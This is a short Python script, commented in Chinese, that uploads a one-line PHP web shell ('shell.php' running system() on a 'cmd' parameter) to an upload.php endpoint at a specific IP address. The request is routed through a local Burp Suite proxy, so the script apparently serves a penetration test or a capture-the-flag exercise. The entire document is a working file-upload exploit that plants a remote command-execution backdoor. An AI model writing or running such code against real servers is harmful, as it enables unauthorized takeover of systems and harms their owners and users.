import requests

url = "http://8.217.104.21:4000/upload.php"

# 生成一个随机标识，便于你在服务器侧定位
content = f"<?php system($_GET['cmd']); ?>"

files = {
    # 字段名可以随意，只要是 multipart/form-data 且包含文件即可
    "file": ("shell.php", content.encode(), "application/octet-stream")
}

# 关键：配置 Burp 代理
proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}



r = requests.post(url, files=files, proxies=proxies, verify=False, timeout=15)
print("Status:", r.status_code)
